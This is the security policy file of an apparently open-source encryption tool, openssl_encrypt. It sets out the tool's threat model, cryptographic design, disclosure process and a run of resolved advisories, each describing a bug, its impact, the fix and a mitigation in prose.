# Security Policy

`openssl_encrypt` is designed with a **Defense in Depth** approach. This file is
the single source of truth for the project's security policy — supported
versions, source-code integrity, cryptographic standards, vulnerability
reporting, and advisories. It lives at the repository root (GitHub Security tab)
and is mirrored to the project wiki by the docs-sync jobs.

## Security Philosophy

Our security model doesn't just focus on data confidentiality but emphasizes
**Metadata Integrity** and **Quantum Resistance**. We believe in transparency;
our cryptographic choices are documented to allow public audit and verification.

## Threat Model & Non-Goals

Stating what the tool defends against — and, just as importantly, what it does
**not** — keeps the security claims elsewhere in this document honest. The
cost/strength estimates in the README and the protections below are only
meaningful within this model.

### Adversary capabilities (assumed)

We assume an adversary who can:

- obtain the **encrypted container** (at rest or in transit) and any number of
  ciphertexts, and store them indefinitely (e.g. "harvest now, decrypt later");
- read, modify, truncate, reorder, or replay the container's **bytes and
  metadata** before it reaches the recipient;
- run **massively parallel** offline guessing against the password/KDF using
  GPU/ASIC clusters (this is why per-guess memory-hardness, not chaining, is the
  load-bearing defense — see the README KDF section);
- access a **future cryptographically-relevant quantum computer** (motivating the
  hybrid PQC layer).

### Protected assets

- **Confidentiality** of the plaintext payload.
- **Integrity / authenticity** of the payload *and* of the metadata bound as AEAD
  associated data (tampering is detected on decrypt; see *Metadata Binding*).
- **Key-recovery resistance** against classical and (via hybrid KEMs) quantum
  attackers, bounded by password strength and KDF parameters.

### Non-goals (explicitly NOT defended)

- **A compromised endpoint.** If the machine running the tool is compromised
  (malware, a hostile OS, a memory-scraping attacker with the process live), the
  password and plaintext are exposed. Secure-memory handling is best-effort
  hardening, not a defense against a privileged local attacker.
- **Traffic analysis & metadata-about-metadata.** File existence, size, count,
  timing, and access patterns are not concealed.
- **Plaintext-length confidentiality.** The standard container does **not** hide
  the plaintext size — ciphertext length leaks plaintext length (minus framing
  overhead). Length-hiding padding is a future consideration (see
  [`openssl_encrypt/docs/FORMAT.md`](openssl_encrypt/docs/FORMAT.md) §17).
- **Side-channels in the host/runtime.** Constant-time behavior cannot be
  guaranteed under CPython (timing, cache, GC, and memory-deallocation
  side-channels are out of scope); we rely on a generic-error policy
  (see *Anti-Oracle Policy*) rather than provable constant-time execution.
- **Supply-chain compromise of the distribution itself.** The integrity tripwire
  (below) detects casual tampering, not a determined supply-chain attacker — see
  the scope note in *Source-Code Integrity Verification*.
- **Foreign-format parsing safety.** Read-only consumption of third-party formats
  (age / OpenPGP) is a distinct, untrusted attack surface and is not covered by
  these guarantees.

## Supported Versions

We take security seriously and provide security updates for the following versions:

| Version | Supported          | End of Life    |
| ------- | ------------------ | -------------- |
| 1.4.x   | :white_check_mark: | TBD            |
| 1.3.x   | :white_check_mark: | TBD            |
| 1.2.x   | :x:                | December 2025  |
| < 1.2   | :x:                | -              |

**Note:** We provide extended security support for both the current major version (1.4.x) and the previous major version (1.3.x). End of life dates will be announced well in advance.

## Source-Code Integrity Verification

Core cryptographic/security source files are covered by a PGP-signed integrity
manifest so tampering can be detected. The manifest is signed by a **dedicated
source-integrity key** (separate from the vulnerability-reporting key below):

- **Source-integrity signing key fingerprint:** `D269D6A5 D6D7CE52 CE1FC71D C2DF2905 9ED65043`
- Key type: Ed25519 (sign-only)

This fingerprint is published here as an **out-of-band reference**. To verify the
source independently, confirm this fingerprint through a channel other than the
repository, then follow `docs/SOURCE_INTEGRITY.md`:

```bash
gpg --verify openssl_encrypt/integrity/manifest.json.asc \
             openssl_encrypt/integrity/manifest.json
```

> The built-in `openssl-encrypt verify-integrity` command is a convenience tripwire,
> not cryptographic proof — the verifier ships in the same package it checks. Only
> manual `gpg` verification against an out-of-band fingerprint is authoritative.
>
> **Scope (what this is *not*).** The signed manifest detects casual or accidental
> tampering of the covered source files after the fact. It is **not** a substitute
> for proper supply-chain integrity — signed/attested release artifacts,
> reproducible builds, and verification of dependencies — and it does not protect
> against an attacker who controls the distribution channel (they can ship a
> matching signature). It also carries an ongoing **maintenance cost**: the
> manifest must be re-signed whenever a covered file legitimately changes, or
> verification produces false alarms. Treat it as defense-in-depth, not as the
> primary supply-chain control.
>
> **Note:** the source-integrity signing key has been rotated from the development
> bootstrap key to the production key generated on a trusted machine (fingerprint
> above); confirm it out-of-band before trusting any verification result.
>
> **Production signing-key fingerprint** — confirm this through an independent channel
> (this repo, the GitLab project page, the maintainer's web-of-trust) before trusting
> any verification result:
>
> ```
> D269D6A5D6D7CE52CE1FC71DC2DF29059ED65043
> ```

## Cryptographic Standards & AEAD

A core requirement of this tool is the cryptographic binding of file metadata
(the JSON header) to the encrypted payload, achieved through **Authenticated
Encryption with Associated Data (AEAD)**.

> The authoritative, byte-level description of the container — including exactly
> which metadata fields are bound as AAD and how they are canonicalized — lives in
> the [On-Disk Format Specification](openssl_encrypt/docs/FORMAT.md) (§6). This policy document
> states intent; FORMAT.md is normative for interoperability.

### Metadata Binding (AAD)

**AEAD algorithms (full AAD binding)** — the Base64-encoded metadata header is
cryptographically bound to the ciphertext via Associated Data:

* **AES-256-GCM**: Standard hardware-accelerated AEAD with AAD binding
* **ChaCha20-Poly1305**: Software-efficient AEAD with AAD binding
* **XChaCha20-Poly1305**: Extended-nonce AEAD with AAD binding
* **AES-256-SIV**: Deterministic AEAD with AAD binding (nonce-misuse resistant)
* **AES-GCM-SIV**: Misuse-resistant AEAD with AAD binding
* **AES-OCB3**: OCB mode AEAD with AAD binding

**Post-Quantum hybrid algorithms** use AEAD ciphers for their symmetric layer:
ML-KEM (512/768/1024, with AES-GCM or ChaCha20-Poly1305), HQC (128/192/256),
MAYO (1/3/5), CROSS (128/192/256), and Kyber (512/768/1024, deprecated naming).
For these: metadata is created before encryption and passed as AAD; any
modification causes authentication failure, and no redundant `encrypted_hash` is
stored.

**Non-AEAD algorithms (hash-based verification):** Fernet (internal HMAC, no AAD
per spec) and Camellia (HMAC-SHA256). For these, `encrypted_hash` is stored in
metadata and verified by hash comparison rather than AAD.

> **Note on Fernet:** Fernet is included for compatibility with the Python
> `cryptography` ecosystem. Payload integrity is guaranteed, but the metadata
> header is not bound to the token via AAD; hash-based verification is used.

## Post-Quantum Cryptography (PQC)

To protect against Cryptographically Relevant Quantum Computers (CRQC), the tool
uses a hybrid KEM (Key Encapsulation Mechanism) layer.

* **Supported algorithms:** ML-KEM, HQC, CROSS, and MAYO.
* **Mechanism:** the PQC secret is fused with a hardened KDF output
  (Argon2id / RandomX) to derive the final session key.

## Anti-Oracle Policy

To mitigate side-channel and padding-oracle attacks, `openssl_encrypt`
implements a strict **generic error policy**:

* Any failure (KDF mismatch, header corruption, or tag-verification failure)
  returns an identical `Decryption Failed` error.
* We do not provide granular error messages that could leak information about
  the internal state of the cryptographic stack.

## Reporting a Vulnerability

We appreciate responsible disclosure of security vulnerabilities. **Do not open a
public GitHub issue for a security report.**

### How to Report

**Preferred Method:** Use GitHub's private security advisory feature
- Go to the repository's **Security** tab → **"Report a vulnerability"**
- Or open one directly: <https://github.com/jahlives/openssl_encrypt/security/advisories/new>

**Alternative Method:** Send an encrypted email
- Email: **tobster@brain-force.ch**
- **Strongly recommended:** use PGP encryption for sensitive details
- PGP Key Fingerprint: `C8E4 C58E 83AB B314 74C0  E108 0271 3C63 792B 8986`
- Key Type: RSA 4096-bit (expires 2029-09-08)
- Download from `keys.openpgp.org` or `gpg --recv-keys C8E4C58E83ABB31474C0E10802713C63792B8986`

Include in your report: a description of the vulnerability, steps to reproduce,
affected versions, potential impact, and any proof-of-concept code.

We are particularly interested in reports concerning:
* Bypassing the AEAD metadata binding
* Flaws in the KDF chain (Argon2id + RandomX fusion)
* Implementation errors in the PQC wrappers

### What to Expect

- **Initial Response:** within 48 hours we acknowledge receipt
- **Status Updates:** every 7 days on our progress
- **Resolution Timeline:** we aim to resolve critical issues within 30 days
- **Disclosure:** we follow coordinated-disclosure practices

### Vulnerability Handling Process

1. **Triage:** verify and assess severity
2. **Fix Development:** develop and test a fix
3. **Release:** release a security patch for supported versions
4. **Announcement:** publish a security advisory with proper credit
5. **CVE Assignment:** critical vulnerabilities receive CVE identifiers

Accepted vulnerabilities are fixed in the next security release, documented in
our advisories, and credited to the reporter (unless anonymity is preferred).
Declined reports receive a detailed explanation and configuration guidance where
relevant.

## Security Advisories

### ADVISORY 2026-69: Recipient Mode Used Identities of Other Algorithms as ML-KEM-768 / ML-DSA-65 — a File Its Recipient Cannot Decrypt, and a Key of the Wrong Length Passed to the Native Library — Resolved

**Severity:** Medium · **CWE-1287** (Improper Validation of Specified Type of Input), **CWE-130** (Improper Handling of Length Parameter Inconsistency)
**Affected versions:** up to and including **1.4.9** / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** `identity create` accepts ML-KEM-512/768/1024 and ML-DSA-44/65/87, but `encrypt --for-identity` used every recipient key as an ML-KEM-768 key and every signing key as an ML-DSA-65 key without checking. Measured on 1.4.9: with an ML-KEM-512 recipient the command exits 0 and the file cannot be decrypted by that recipient; with an ML-DSA-44 signer the file's signature never verifies; ML-KEM-1024 and ML-DSA-87 identities fail with an unrelated error and no file.

**Impact:** a file encrypted only for ML-KEM-512 recipients is lost if the plaintext is not kept (for example with `--shred`). The 800-byte key was handed to an encapsulation routine that expects 1184 bytes; what the native library reads beyond the key was not examined. Confidentiality towards third parties was not found to be affected.

**Fixed in 1.4.10 / 1.5.0:** a recipient that is not ML-KEM-768 or a signer that is not ML-DSA-65 is refused before anything is read or written; key, ciphertext and signature lengths are compared with the algorithm's before every call into the native library. Files written by earlier releases decrypt as before for their ML-KEM-768 recipients.

**Mitigation for existing installs:** upgrade to 1.4.10. Use identities created with the default algorithms for file encryption; re-encrypt, from the plaintext, files that were written for an ML-KEM-512 recipient.

**Disclosure:** tracked as gitlab#427 / GHSA-6m45-mw4r-hhcf, published with the 1.4.10 / 1.5.0 release. **Credit:** found by the project's own review while running the documentation examples.

### ADVISORY 2026-68: Encoding Errors Showed a Byte of the Password and Its Position — Resolved

**Severity:** Low · **CWE-209** (Generation of Error Message Containing Sensitive Information)
**Affected versions:** up to and including **1.4.9** / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** a password containing a byte that is not valid in the locale's encoding — read from `--password-file`, `--password-fd`, the environment or the prompt — ended in an error text or traceback of the form "can't decode byte 0xe4 in position 4".

**Impact:** one byte of the password and its position reach the terminal, a log or a wrapper's captured output.

**Fixed in 1.4.10 / 1.5.0:** password files and descriptors accept such bytes (the same bytes are used on encryption and decryption); prompts and standard input answer with a fixed message. Passwords that were accepted before produce the same key.

**Mitigation for existing installs:** upgrade to 1.4.10; treat a password as partly disclosed if such an error text was logged somewhere others can read.

**Disclosure:** tracked as gitlab#424 / GHSA-mpg6-rpw5-64mq, published with the 1.4.10 / 1.5.0 release. **Credit:** found by the project's own pre-release review.

### ADVISORY 2026-67: Output Files Were Written Through a Link Planted at the Output Name — Resolved

**Severity:** Medium · **CWE-59** (Improper Link Resolution Before File Access), **CWE-367** (Time-of-check Time-of-use Race Condition)
**Affected versions:** up to and including **1.4.9** / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** an output file other than the input was opened like any file. A link at the output name was followed, and the name `encrypt` derives when no `-o` is given (`<input>.encrypted`) was not reserved beforehand. A new output existed with the mode the umask leaves until its mode was set.

**Impact:** in a directory that somebody else can write to, a planted link made `encrypt` or `decrypt` overwrite the file the link points to (any file the user may write) and set it to mode 0600; the plaintext of a decryption could be redirected the same way.

**Fixed in 1.4.10 / 1.5.0:** outputs are created exclusively and owner-only; an existing output has to be the user's own, single-named file; a link to a regular file, a hard-linked file, another user's file and a pipe that appears after the output was claimed are refused, before the password is asked. Devices are written as before. On the 1.4 line `decrypt -o` still replaces an existing own file, as 1.4.9 did.

**Mitigation for existing installs:** upgrade to 1.4.10. Until then: do not encrypt or decrypt into directories that other users can write to.

**Disclosure:** tracked as gitlab#423 / GHSA-r7hj-hv2p-f9wx, published with the 1.4.10 / 1.5.0 release. **Credit:** found by the project's own pre-release review.

### ADVISORY 2026-66: `--keyring-store` Stored the Old Password on `rekey` and a Wrong Password After a Failed `decrypt` — Resolved

**Severity:** Low · **CWE-684** (Incorrect Provision of Specified Functionality), **CWE-522** (Insufficiently Protected Credentials)
**Affected versions:** up to and including **1.4.9** / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** `rekey --keyring-store LABEL` wrote the old password to the system keyring under the label. `decrypt --keyring-store LABEL` wrote the password it was given even when the decryption failed.

**Impact:** after a rekey the keyring entry does not open the file, and a password that was retired — possibly because it had leaked — stays in the keyring where the user believes the new one is. A mistyped password is stored as if it were valid.

**Fixed in 1.4.10 / 1.5.0:** the entry is written only after the operation succeeded and holds the password that protects the file (the new one for `rekey`).

**Mitigation for existing installs:** upgrade to 1.4.10 and store the current password again for files that were rekeyed with `--keyring-store`; delete keyring entries that hold retired passwords.

**Disclosure:** tracked as gitlab#422 / GHSA-q77w-89gp-pr95, published with the 1.4.10 / 1.5.0 release. **Credit:** found by the project's own pre-release review.

### ADVISORY 2026-65: `shred` of a Directory Without `--recursive` Destroyed the Whole Tree — Resolved

**Severity:** Medium · **CWE-684** (Incorrect Provision of Specified Functionality)
**Affected versions:** up to and including **1.4.9** / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** `shred -i DIR` without `--recursive` asked one yes/no question and then overwrote and deleted everything below the directory. A link to a directory written with a trailing slash (`link/`) was followed.

**Impact:** irreversible loss of data that the command line did not ask to destroy — a habitual or piped "y", or a wildcard that matched a directory, was enough.

**Fixed in 1.4.10 / 1.5.0:** without `--recursive` an empty directory is removed and a populated one is refused with nothing touched; there is no question. A link to a directory is refused with and without `--recursive`.

**Mitigation for existing installs:** upgrade to 1.4.10. Until then: never name a directory to `shred` unless the whole tree is meant.

**Disclosure:** tracked as gitlab#421 / GHSA-cfr4-rgwq-xm74, published with the 1.4.10 / 1.5.0 release. **Credit:** found by the project's own pre-release review.

### ADVISORY 2026-64: Several Failures Ended With Exit Status 0 and No Output File — Resolved

**Severity:** Medium · **CWE-394** (Unexpected Status Code or Return Value), **CWE-252** (Unchecked Return Value)
**Affected versions:** up to and including **1.4.9** / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** some failures inside the command dispatch returned a value that the entry points did not turn into the process exit status: an unknown or unavailable cipher in a `--cascade` chain, a chain that fails the diversity rule, an unknown cascade preset, a failed steganography step, and `verify-usb` / `create-usb` without their path. The process exited 0; under `--quiet` it printed nothing, and under `--json` it produced no document.

**Impact:** a script that checks the exit status treats a file that was never written as encrypted — and may go on to delete the plaintext — or treats a drive that was never verified as verified.

**Fixed in 1.4.10 / 1.5.0:** all of these exit 1, print the reason also under `--quiet`, leave no empty output file and produce the `--json` error document.

**Mitigation for existing installs:** upgrade to 1.4.10. Until then: check that the output file exists and is not empty instead of relying on the exit status, in particular with `--cascade`.

**Disclosure:** tracked as gitlab#420 / GHSA-hm96-rrrr-jgcr, published with the 1.4.10 / 1.5.0 release. **Credit:** found by the project's own pre-release review.

### ADVISORY 2026-63: A PBKDF2 Count Was Recorded and Counted as Key Stretching on a Derivation That Never Runs PBKDF2 — Files With an Unstretched Key — Resolved

**Severity:** Medium · **CWE-916** (Use of Password Hash With Insufficient Computational Effort), **CWE-684** (Incorrect Provision of Specified Functionality)
**Affected versions:** **1.4.0** up to and including **1.4.9** where the independent-XOR derivation was chosen, by default from **1.4.8** (file format 14) / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** the independent-XOR key derivation does not contain a PBKDF2 stage. A PBKDF2 count that reached it — from a template (`encrypt -t`), from `rekey --pbkdf2-iterations`, or from the `hash_config` of an API caller — was nevertheless written into the header, and the check that refuses a configuration without key stretching counted it as stretching. A configuration whose only stretching was PBKDF2 (alone, or next to HKDF, which does not stretch) was accepted and the key was derived from the password without any stretching. Measured on 1.4.9: a template with HKDF and 1,000,000 PBKDF2 iterations encrypts in 0.2 seconds and the header records the iterations. Two API routes gave the same result without a count from the caller: `encrypt_file_with_keystore` without a configuration, and the fast rekey of an envelope file whose derivation stretches nothing.

**Impact:** for such a file every password guess costs an attacker about one hash, so a password that would withstand a stretched derivation can be found by offline guessing. Files whose configuration also had hash rounds, Argon2, Scrypt, Balloon or RandomX keep that stretching; only the PBKDF2 part is missing. The plain command line without a template is not affected: `--quick`, `--standard`, `--paranoid` and the shipped templates carry no PBKDF2 count, and `encrypt --pbkdf2-iterations` was already refused.

**How to recognise an affected file:** `info` of 1.4.10 shows the note "recorded, not applied" for the PBKDF2 rounds of such a file and says what else stretches its key, or that nothing does.

**Fixed in 1.4.10 / 1.5.0:** on that derivation the command line refuses a template with a count and `rekey --pbkdf2-iterations`; the API refuses a count when nothing else stretches the key and otherwise drops it with a warning; a count is never recorded there. The two API routes use a stretching derivation. With `--use-xor-composition` on the 1.4 line PBKDF2 runs and is recorded as before. Decryption is unchanged.

**Mitigation for existing installs:** upgrade to 1.4.10, check files written with a custom template or through the API with `info`, and encrypt again those whose key nothing stretches (and change the password if the file may have been copied).

**Disclosure:** tracked as gitlab#416 / GHSA-jw42-974r-hpxh, published with the 1.4.10 / 1.5.0 release. **Credit:** found by the project's own pre-release review.

### ADVISORY 2026-62: In-Place `rekey` and `decrypt --overwrite` of an ASCII-Armored File Worked on a Temporary Copy — the File Kept Its Old Password, Plaintext Landed in the Temporary Directory — Resolved

**Severity:** High · **CWE-684** (Incorrect Provision of Specified Functionality), **CWE-377** (Insecure Temporary File)
**Affected versions:** up to and including **1.4.9** / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** ASCII-armored input is de-armored into a temporary copy before it is processed. The in-place operations then acted on that copy instead of the user's file. `rekey -i secret.asc` exited 0 and reported success (`--json` named the temporary path) while `secret.asc` was unchanged. `decrypt -i secret.asc --overwrite` wrote the plaintext to a file in the temporary directory and left `secret.asc` encrypted.

**Impact:** a password that was rotated because it had leaked kept opening the file, and the owner had no indication. The plaintext of a `decrypt --overwrite` existed in `$TMPDIR` under the process umask until the temporary file was cleaned up.

**How to recognise an affected file:** an armored file that was rekeyed in place with an affected release still opens with the old password.

**Fixed in 1.4.10 / 1.5.0:** both operations act on the user's file. A rekeyed file is armored again and installed only if the file still holds the bytes that were read. The plaintext of `decrypt --overwrite` is written to an exclusively created, owner-only file beside the target and never to the temporary directory. `decrypt -i /dev/stdin --overwrite` is refused.

**Mitigation for existing installs:** upgrade to 1.4.10 and repeat the rekey of armored files that were rekeyed in place. Until the upgrade: rekey armored files with `-o` to a new file, or de-armor first.

**Disclosure:** tracked as gitlab#415 / GHSA-87r5-hrjg-xm4x, published with the 1.4.10 / 1.5.0 release. **Credit:** found by the project's own pre-release review.

### ADVISORY 2026-61: `rekey` Silently Dropped a File's Hardware Token or Remote Pepper — Resolved

**Severity:** Medium · **CWE-308** (Use of Single-factor Authentication), **CWE-684** (Incorrect Provision of Specified Functionality)
**Affected versions:** up to and including **1.4.9** / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** a file encrypted with a hardware token (`--hsm`) or a remote pepper needs that second factor in addition to the password. `rekey` used the factor to decrypt and, unless the same option was given again for the new file, wrote the result without it. The command exited 0 and said nothing.

**Impact:** after such a rekey the password alone opens the file. An owner who relies on the token or the pepper server as a second factor has lost it without notice.

**How to recognise an affected file:** `info` shows no hardware-token or pepper entry for a file that had one before it was rekeyed.

**Fixed in 1.4.10 / 1.5.0:** `rekey` refuses, before the old password or the token is used, unless the same kind of second factor is given again or `--allow-drop-second-factor` states that dropping it is intended; the written header is checked before the file is installed. `rekey --pepper` seals a new pepper under the new password. Existing files decrypt as before.

**Mitigation for existing installs:** upgrade to 1.4.10, check rekeyed files with `info`, and rekey the affected ones again with the token or pepper option. Until the upgrade: always repeat `--hsm ...` / the pepper options on `rekey`.

**Disclosure:** tracked as gitlab#414 / GHSA-3xc2-vmvf-8jw5, published with the 1.4.10 / 1.5.0 release. **Credit:** found by the project's own pre-release review.

### ADVISORY 2026-60: Signed Recipient-Mode Files Did Not Bind the Encrypted Content to the Signature — a Co-Recipient Could Replace the Content — Resolved

**Severity:** High · **CWE-345** (Insufficient Verification of Data Authenticity), **CWE-347** (Improper Verification of Cryptographic Signature)
**Affected versions:** **1.4.9** (files written and read by 1.4.9; files written by 1.4.0 to 1.4.8 carry a second signed digest that was checked) / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** in a file written with `encrypt --for-identity ... --sign-with ...` the sender's ML-DSA signature covers the metadata. The metadata holds a SHA-256 digest of the encrypted content, but decryption did not compare the content with it. Every recipient of the file can derive the content key. One of them could therefore keep the signed metadata byte for byte, encrypt other content under the same key and pass the file on; the other recipients saw "Signature verified" for content the sender never wrote.

**Impact:** forgery of signed content by somebody who is a legitimate recipient of the original file. Confidentiality is not affected, and somebody who is not a recipient cannot do this.

**Fixed in 1.4.10 / 1.5.0:** decryption compares the content with the signed digest, in constant time and before any key is unwrapped or derived, and refuses a mismatch. A signed file without a usable digest is refused on the 1.5 line and decrypts with a warning on the 1.4 line (no release wrote such a file). The signature algorithm named by the file has to be the sender identity's, and the "verified" line shows the sender's local identity name. `docs/FORMAT.md` 1.5.1 makes the comparison mandatory for other implementations.

**Mitigation for existing installs:** upgrade to 1.4.10. Signed files received through another recipient while 1.4.9 was in use can be checked by decrypting them again with 1.4.10: a replaced content is refused.

**Disclosure:** tracked as gitlab#413 / GHSA-f22v-vmmh-cpm3, published with the 1.4.10 / 1.5.0 release. **Credit:** found by the project's own pre-release review.

### ADVISORY 2026-59: Unlocking a Portable Drive Wrote the Decrypted Data Through a Link Planted on the Drive — Resolved

**Severity:** Low · **CWE-59** (Improper Link Resolution Before File Access)
**Affected versions:** up to and including **1.4.9** / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** `unlock` created `data/unlocked` on the drive with "exists is fine" and then resolved it; the drive's own script did the same with `data/decrypted`. Somebody with write access to the drive while it was out of the owner's hands could plant a link under that name. The next unlock wrote the vault's cleartext wherever the link pointed — off the drive — while reporting the drive directory. `verify-usb` does not look below `data/`.

**Impact:** cleartext of the vault is written to a place of the attacker's choosing on the owner's machine (for example a synchronised or shared folder). The attacker needs write access to the drive and a place on the owner's machine that they can read.

**Fixed in 1.4.10 / 1.5.0:** the destination and `data/` itself are claimed as real directories and written without following a link; a link, junction or non-directory is refused. `verify-usb` reports a link at `data/unlocked` or `data/decrypted`. The drive's own script is part of the drive: drives created with an earlier release get the fixed script when the drive is created again with 1.4.10.

**Mitigation for existing installs:** upgrade to 1.4.10 and re-create portable drives. Until then: check that `data/unlocked` and `data/decrypted` are not links before unlocking a drive that was out of your hands.

**Disclosure:** tracked as gitlab#418 / GHSA-gjmc-jfqm-8p5v, published with the 1.4.10 / 1.5.0 release. **Credit:** found by the project's own pre-release review.

### ADVISORY 2026-58: `keystore export-qr` Wrote the Key Image With the Umask's Mode, Through a Link and Over an Existing File — Resolved

**Severity:** Medium · **CWE-732** (Incorrect Permission Assignment for Critical Resource), **CWE-59** (Improper Link Resolution Before File Access)
**Affected versions:** up to and including **1.4.9** / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** `keystore export-qr` exports the private key unless `--public-only` is given, and the image holds it decrypted. The image was written by the image library like any file: with the mode the umask leaves (world-readable as a rule), through a link at the output name, and over an existing file.

**Impact:** an image of a private export was readable by other local users, and for every export a link planted at the output name redirected the write and an existing file was overwritten. In the project's own test a private export of an ML-KEM key stopped with an error before anything was written (the key is larger than the QR path accepted), so the exposure of a private key depends on the key type; which key types exported successfully on released versions was not measured.

**Fixed in 1.4.10 / 1.5.0:** every image is created exclusively and without following a link, owner-only (0600) when it holds a private key; an existing name is refused, and a failed export removes what it created. New option `--include-private`: the 1.5 line refuses an export that names neither `--public-only` nor `--include-private`; the 1.4 line keeps the previous default and warns.

**Mitigation for existing installs:** upgrade to 1.4.10; set the mode of existing key images to owner-only or delete them, and consider a key whose private image was readable by others as disclosed.

**Disclosure:** tracked as gitlab#417 / GHSA-7c75-682p-25w3, published with the 1.4.10 / 1.5.0 release. **Credit:** found by the project's own pre-release review.

### ADVISORY 2026-57: `--algorithm` Without a Hash or KDF Option Was Silently Replaced by the Default Cascade — an ML-KEM Request Produced a File Without Post-Quantum Protection — Resolved

**Severity:** Medium · **CWE-757** (Selection of Less-Secure Algorithm During Negotiation), **CWE-684** (Incorrect Provision of Specified Functionality)
**Affected versions:** **1.4.2** up to and including **1.4.9** (measured by running the tags: 1.4.1 writes the requested algorithm, 1.4.2 and 1.4.9 write the cascade) / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** `encrypt --algorithm X` without any hash-rounds or `--enable-*` option, and `encrypt --standard --algorithm X`, applied the standard profile. That profile selects a cascade preset, and the encryption then used the cascade — AES-256-GCM followed by ChaCha20-Poly1305 — instead of the requested algorithm. `rekey --algorithm X` behaved the same. With `--algorithm ml-kem-768-hybrid --pqc-store-key` (the form several guides showed) a key pair was generated and then not used: the file is a symmetric cascade file with no post-quantum key encapsulation. The only trace were the status lines "Using cascade preset" and "Encrypting content with cascade", which `--quiet` suppresses; the command exited 0. With `--quick`, `--paranoid`, a template (`-t`) or any explicit hash or KDF option the requested algorithm was used.

**Impact:** the symmetric protection of such files is not weaker than requested — the cascade contains AES-256-GCM, and the profile's Argon2 + RandomX key derivation was applied. But a file its owner believes to be protected by ML-KEM against an attacker with a quantum computer has no post-quantum component, and a file meant for a specific single cipher (for example for another implementation) was written as a cascade.

**How to recognise an affected file:** `info` shows "Cipher Chain: aes-256-gcm -> chacha20-poly1305" and no post-quantum section for a file that was encrypted with `--algorithm ml-kem-...`.

**Fixed in 1.4.10 / 1.5.0:** an algorithm given on the command line (other than the parser default `fernet`) wins over the cascade of the default profile and of `--standard`; the profile's key derivation stays. An explicit `--algorithm fernet` is still replaced by the profile and a note says so. `encrypt` without `--algorithm` still writes the cascade. Existing files decrypt as before.

**Mitigation for existing installs:** upgrade to 1.4.10, check files that were meant to be post-quantum protected with `info`, and encrypt the affected ones again (decrypt, then `encrypt --algorithm ml-kem-768-hybrid --pqc-store-key`, or with a key file or keystore). Until the upgrade: give a hash or KDF option, `--quick` or `--paranoid` together with `--algorithm`.

**Disclosure:** tracked as gitlab#411 / GHSA-8p93-7mwq-c3gf, published with the 1.4.10 / 1.5.0 release. **Credit:** found by the project's own review while verifying the README examples.

### ADVISORY 2026-56: Files Encrypted With a RandomX Option but Without `--enable-randomx` Have a Key That Does Not Depend on the Password — Resolved

**Severity:** High · **CWE-321** (Use of Hard-coded Cryptographic Key), **CWE-916** (Use of Password Hash With Insufficient Computational Effort)
**Affected versions:** **1.4.2** up to and including **1.4.9** (measured by running the tags; 1.4.0 and 1.4.1 are not affected) / pre-**1.5.0** (1.5.x). **Fixed in 1.4.10 (1.4.x line) and 1.5.0 (1.5.x line).**

**Summary:** `encrypt` with a RandomX option at a non-default value — `--randomx-mode fast`, `--randomx-height N` (N other than 1) or `--randomx-hash-len N` (N other than 32) — but without `--enable-randomx` recorded a RandomX stage as enabled with zero rounds; the option also replaced the default Argon2 + RandomX profile, so nothing else was configured. On the independent-XOR key derivation the component of the zero-round stage cancels the component that carries the password. When nothing else on the command line reached the key — no other key-derivation stage and no rounds of a hash this derivation applies (a PBKDF2 iteration count, a hardware-token pepper and rounds of SHA-384, SHA-224, SHA3-384, SHA3-224 or SHAKE-128, which this derivation records but does not run, do not count) — the file key is the same for every password (measured on 1.4.9, for example with `--randomx-mode fast --sha384-rounds 100000`). That derivation is the default of 1.4.8 and 1.4.9; in 1.4.2 to 1.4.7 it is used with `--independent-xor` (with the default derivation of those releases the same command line fails and writes nothing).

**Impact:** anyone who has such a file can decrypt it with any password, and can create or change such a file so that it decrypts "successfully" with the owner's password. A successful decryption therefore proves nothing about who wrote the file. Not affected: command lines that also gave `--enable-randomx`, `--enable-argon2`, `--standard` or `--use-xor-composition`, and files written without a RandomX option. Where rounds of an applied hash (for example SHA-256, SHA-512, SHA3-256, SHA3-512, BLAKE2b, BLAKE3 or SHAKE-256) or another KDF stage ran beside the zero-round stage, the key still depends on the password; the stage merely contributed nothing.

**How to recognise an affected file:** `info` and the compatibility assessment print "key derivation stage ran zero times: randomx"; the header records `randomx` as enabled with `rounds: 0`.

**Fixed in 1.4.10 / 1.5.0:** no writer produces a zero-round RandomX stage any more, on the command line or through the Python API. The 1.4 line still decrypts existing files of this kind — so that their content can be recovered — and prints a warning that `--quiet` does not suppress and that names the file in the `warnings` member of the `--json` document. The 1.5 line refuses them and names the reason; `OPENSSL_ENCRYPT_ALLOW_DROPPED_KDF=randomx-zero-round` allows the decryption once. `OPENSSL_ENCRYPT_REFUSE_DROPPED_KDF=1` makes both lines refuse such files. On both lines `add-recovery` and `remove-recovery` refuse such a file and `rekey` re-encrypts it with a new file key instead of re-wrapping the old one.

**Mitigation for existing installs:** upgrade to 1.4.10, run `info` on files that were encrypted with a RandomX option, decrypt the affected ones and encrypt them again. Treat their content as disclosed to everyone who could read the file, and as unauthenticated. Until the upgrade: always give `--enable-randomx` together with any other RandomX option.

